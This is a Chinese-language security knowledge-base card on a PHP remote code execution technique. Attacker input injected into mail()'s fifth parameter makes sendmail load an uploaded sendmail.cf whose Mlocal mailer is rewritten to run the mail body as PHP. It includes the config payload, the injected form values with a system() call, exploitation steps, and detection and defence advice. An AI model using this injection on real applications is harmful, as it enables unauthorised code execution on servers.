---
id: web-php-rce-sendmail-cf-upload-mlocal-php-mailer-code-exec
title: PHP mail() 第五参数注入 sendmail -C 加载上传的 sendmail.cf：把 Mlocal 邮件程序改成 /usr/bin/php，让邮件正文被 PHP 解析执行
type: scenario
domain: web
path: web/php/rce
technique: sendmail-cf-upload-mlocal-php-mailer-code-exec
tags:
- php
- rce
- sendmail
- mail
- argument-injection
- config-injection
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1520
  verified_at: '2026-12-22T09:37:21+08:00'
  notes: 已对照原文与 12 张本地图逐张核对：02 图漏洞页 email 进 PHPMailer setFrom 再进 mail() 第五参数；08 图表单 email=123@456 -oQ/tmp/ -C./upload/sendmail_cf、message=<?php system("touch /tmp/conf"); ?>；09 图终端显示 Mlocal(P=/usr/bin/php, A=php -- $u $h ${client_addr}) 与 ls /tmp 出现 conf；原文代码块把 -C 误写为 -X 但语义与截图均为 -C，卡内已注明；原文来源名未入卡；dedup 除自身外 top 为 related(0.956)，既有 -C/-X 卡为文件读/写 webshell，本卡为上传改写 sendmail.cf 换 Mlocal 解释器致代码执行，机制与前提不同，保留
url: /docs/web/php/rce/web-php-rce-sendmail-cf-upload-mlocal-php-mailer-code-exec/
draft: false
kb_aliases:
- sendmail.cf 上传 RCE
- sendmail -C 配置文件 代码执行
- Mlocal P=/usr/bin/php
- mail() 第五参数 sendmail 配置劫持
- php -- $u $h ${client_addr}
- sendmail 配置覆盖 php 解析邮件正文
---

## 一句话结论

当 PHP 应用把用户输入拼进 `mail()` 第五个参数（additional_parameters）且存在一个可上传静态文件的位置时，攻击者可上传一份「复制原 sendmail.cf 并在末尾追加 `Mlocal` 配置（`P=/usr/bin/php`、`A=php -- $u $h ${client_addr}`）」的文件，再用 `-C./upload/sendmail_cf` 让 sendmail 以它作临时配置文件发送邮件；sendmail 会把邮件正文经 stdin 交给 `php` 解释，邮件正文里的 PHP 代码因此被执行（原文实测正文 `<?php system("touch /tmp/conf"); ?>` 落地了 `/tmp/conf`）。该手法用于写不了 web 目录或上传文件不可执行时仍要拿到代码执行。

## 原理

- **注入面**：`mail()` 第五参数会原样拼到 `/usr/bin/sendmail -t -i -f<to>` 命令行上（PHP 只用 escapeshellcmd 级过滤，不禁止以空格分隔的 sendmail 选项）；攻击者可控的 email 字段进入该参数（原文环境为 PHPMailer 的 setFrom → sendFrom → mail() 第五参数）。
- **sendmail 的 `-C file`**：用指定文件替代默认配置文件；官方手册注明此时 sendmail 放弃 setuid 特权、按调用者权限读该文件，因此 web 用户自己上传的文件可以被当配置加载。
- **sendmail.cf 的 `Mlocal` mailer**：本地投递由 `Mlocal` 定义：`P=` 本地投递程序路径，`F=` 标志，`S=/R=` 发件人/收件人地址重写规则集，`A=` 传给程序的参数模板；sendmail 把邮件内容经标准输入交给该程序。
- **改成 PHP 解释器**：在配置副本末尾追加
  `Mlocal, P=/usr/bin/php, F=lsDFMAw5:/|@qPn9S, S=EnvFromL/HdrFromL, R=EnvToL/HdrToL, T=DNS/RFC822/X-Unix, A=php -- $u $h ${client_addr}`。
  `A=php -- $u $h ${client_addr}` 中 `--` 之后没有脚本文件，php CLI 从标准输入（即邮件正文）读取 PHP 代码执行（原文表述：覆盖默认的解析，使用 php 来解析邮件内容）。
- **为什么能执行**：sendmail 以新配置的 Mlocal 程序做本地投递 → 程序是 php → 正文作为 stdin 脚本被解释 → 把 `<?php ... ?>` 放进邮件正文即执行任意 PHP 代码（权限为 sendmail/web 用户）。
- **成立前提**：有一个静态文件上传点；上传文件对 web 用户可读；`-C` 可用且 MTA 为 sendmail 兼容。
- **原文笔误**：原文代码块与“最后系统执行的命令”把 `-C` 写成 `-X`（`-X./upload/sendmail_cf`），但正文语义（“用这个上传的静态文件为临时配置文件”）与原文截图中的表单输入均为 `-C./upload/sendmail_cf`；本卡按 `-C` 记录。

## 触发条件

- PHP 应用把用户可控字符串拼进 `mail()` 的第五个参数（如 PHPMailer `setFrom($email)` 的 mail 分支 → `-f$email`）。
- 系统 MTA 为 sendmail 兼容且支持 `-C` 指定替代配置文件；上传文件对 web 用户可读。
- 存在可上传文件（静态文件）的位置，能把改好的 sendmail.cf 放上去。
- 能控制邮件正文（表单 message 字段）。
- 仅限授权测试环境。

## 利用步骤

1. 确认 mail() 第五参数可控（原文：email 字段 → PHPMailer setFrom → mail() 第五参数）。
2. 复制一份目标系统的 `/etc/mail/sendmail.cf`（原文笔误写作 sendmail.cg），在末尾追加 Mlocal 配置块（见 PoC）。
3. 通过上传点上传该文件（原文示例路径 `./upload/sendmail_cf`）。
4. 表单提交：email 字段 `123@456 -oQ/tmp -C./upload/sendmail_cf`；message 字段为要执行的 PHP 代码（原文示例 `<?php system("touch /tmp/conf"); ?>`）。
5. 触发发信：sendmail 以 `-C` 加载上传的配置，本地投递由 php 解释邮件正文，PHP 代码执行。
6. 验证：原文截图显示执行后 `/tmp` 下出现 `conf` 文件。

## PoC

追加到 sendmail.cf 副本末尾的 Mlocal 配置（原文）：

```text
Mlocal,      P=/usr/bin/php, F=lsDFMAw5:/|@qPn9S, S=EnvFromL/HdrFromL,
                R=EnvToL/HdrToL,
        T=DNS/RFC822/X-Unix,
        A=php -- $u $h ${client_addr}
```

表单输入（原文截图）：

```text
email:   123@456 -oQ/tmp -C./upload/sendmail_cf
message: <?php system("touch /tmp/conf"); ?>
```

实际执行的命令（原文）：

```text
/usr/bin/sendmail -t -i -f 123@456 -oQ/tmp -C./upload/sendmail_cf
```

（原文代码块此处写作 `-X`，按语义与截图应为 `-C`。）

## 变体与关联

- 同一注入点的其它 sendmail 选项利用（-C/-X 读文件、-X 写 webshell）见 [[web-php-rce-mail-fifth-param-sendmail-c-config-x-log-file-read]]；PHPMailer CVE-2016-10033 的 `-f` 注入见 [[web-php-rce-phpmailer-cve-2016-10033-sender-email-sendmail-queuedirectory-x-log-webshell]]。
- 若 MTA 为 exim4，`-C` 不适用，改用 -be 字符串扩展（见 [[web-php-rce-phpmailer-exim-be-expansion-command-exec]]）。
- 变体：`A=` 中的解释器可换成其它读 stdin 的程序（sh、perl 等）；也可用 `P=` 指向其它可执行文件。
- 适用场景：写不了 web 目录 / 不知道 web 根路径 / 上传的静态文件不可执行时，用配置劫持换解释器。

## 检测与防御

- 检测：上传目录/web 目录出现内容含 `Mlocal`、`P=/usr/bin/php`、`A=php --` 的 sendmail.cf 副本；进程审计中 web 用户执行 `sendmail -C <非默认配置>`；sendmail 日志中的替代配置记录。
- 防御：不要将用户输入拼进 mail() 第五参数（严格白名单发件地址或改用 SMTP 库）；上传目录禁止上传 .cf/配置文件且不被 web 用户当作配置读取；WAF 对 `-C`、`-X`、`-OQueueDirectory`、`Mlocal` 等特征告警；改用 postfix/exim 等不支持 `-C` 的 MTA；最小权限运行。
- 响应：清理上传文件与配置副本，检查 /tmp 等目录异常文件，排查邮件正文注入的 PHP 载荷。
